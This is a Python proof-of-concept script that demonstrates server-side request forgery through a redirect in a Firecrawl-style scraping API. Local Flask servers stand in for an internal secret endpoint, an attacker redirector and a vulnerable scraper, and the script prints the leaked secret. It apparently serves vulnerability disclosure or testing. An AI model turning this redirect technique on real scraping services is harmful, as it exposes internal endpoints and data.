import json
import os
import threading
import time

from dotenv import load_dotenv
from flask import Flask, Response, jsonify, redirect, request
from werkzeug.serving import make_server

import requests
import sys

sys.path.append("firecrawl-1.0.0/apps/python-sdk")
import firecrawl


def internal_app(secret):
    app = Flask("internal")

    @app.get("/secret")
    def secret_route():
        return Response(secret, mimetype="text/plain")

    return app


def malicious_app(target):
    app = Flask("malicious")

    @app.get("/")
    def redirect_route():
        return redirect(target, code=302)

    return app


def vulnerable_app():
    app = Flask("firecrawl")

    @app.post("/v1/scrape")
    def scrape():
        payload = request.get_json(force=True, silent=False)
        url = payload.get("url") if payload else None
        if not url:
            return jsonify({"success": False, "error": "Missing url"}), 400
        try:
            resp = requests.get(url, timeout=5, allow_redirects=True, headers={"User-Agent": "FirecrawlPoC/1.0"})
        except Exception as exc:
            return jsonify({"success": False, "error": str(exc)}), 500
        body = {
            "success": True,
            "data": {
                "markdown": resp.text,
                "metadata": {
                    "sourceURL": url,
                    "finalURL": resp.url,
                    "statusCode": resp.status_code,
                },
            },
        }
        return jsonify(body), 200

    return app


def start_server(app, host, port):
    server = make_server(host, port, app)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server


def main():
    if load_dotenv() is None:
        print("[!] Warning: .env file not found or could not be loaded.")

    secret = "INTERNAL SECRET"
    internal_port = 9001
    attacker_port = 9002
    api_port = 9003

    internal_server = start_server(internal_app(secret), "127.0.0.1", internal_port)
    redirect_target = f"http://127.0.0.1:{internal_port}/secret"
    malicious_server = start_server(malicious_app(redirect_target), "127.0.0.1", attacker_port)
    vulnerable_server = start_server(vulnerable_app(), "127.0.0.1", api_port)

    time.sleep(0.5)

    api_key = os.getenv("API_KEY", "demo-key")
    client = firecrawl.FirecrawlApp(api_key=api_key, api_url=f"http://127.0.0.1:{api_port}")

    attacker_url = f"http://127.0.0.1:{attacker_port}/"
    print(f"[+] Triggering scrape against malicious URL: {attacker_url}")
    print(f"[+] Malicious server will redirect Firecrawl to {redirect_target}")

    try:
        data = client.scrape_url(attacker_url)
        print("\n[+] Firecrawl returned data:")
        print(json.dumps(data, indent=2))
        print("\n[!] The response includes data fetched from an internal endpoint, demonstrating SSRF via redirect.")
    finally:
        for server in (vulnerable_server, malicious_server, internal_server):
            server.shutdown()
            server.server_close()


if __name__ == "__main__":
    main()
